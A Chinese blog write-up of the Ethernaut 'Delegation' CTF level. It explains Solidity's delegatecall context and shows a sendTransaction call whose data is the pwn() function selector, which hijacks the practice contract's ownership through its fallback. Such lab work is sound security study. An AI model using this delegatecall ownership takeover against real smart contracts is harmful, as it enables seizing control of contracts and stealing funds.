---
title: "Ethernaut 06 · Delegation"
status: "published"
publishedAt: "2022-11-20T12:00:00+08:00"
summary: "观察委托调用中的执行上下文。"
category: "Ethernaut"
seriesOrder: 6
tags: ["Ethernaut", "合约安全", "委托调用", "EVM"]
---

![文章封面](./images/photo-f1d302fa23e0.webp)

silidity中关于委托调用的描述：

**委托调用/代码调用和库**
有一种特殊类型的消息调用，被称为 **委托调用(delegatecall)** 。它和一般的消息调用的区别在于，目标地址的代码将在发起调用的合约的上下文中执行，并且 `msg.sender` 和 `msg.value` 不变。 这意味着一个合约可以在运行时从另外一个地址动态加载代码。存储、当前地址和余额都指向发起调用的合约，只有代码是从被调用地址获取的。 这使得 Solidity 可以实现”库“能力：可复用的代码库可以放在一个合约的存储上，如用来实现复杂的数据结构的库。

一个经典的delegationcall漏洞因为要触发delegation的fallback函数，里面代码`(bool result,) = address(delegate).delegatecall(msg.data)`
，那么我们Low level interactions的时候，传入的calldata应该是函数选择器

所以，我们应该首先计算pwn（）方法的keccak256的值，然后通过消息调用，将求出的值前八位（就是函数选择器）作为msg.data传入，最后直接成功!\

![Ethernaut 06 · Delegation · 图 1](./images/figure-01.png)

await sendTransaction({
from: "0x0c04d5915640D23FDC5f8ecaCC3197d8b94f5474",//我的钱包地址
to: "0x187EFbED379e0161c24247589CD0e8fB6bEC35eB",//目标合约地址
data: "0xdd365b8b0000000000000000000000000000000000000000000000000000000000000000"函数选择器
});

![Ethernaut 06 · Delegation · 图 2](./images/figure-02.png)
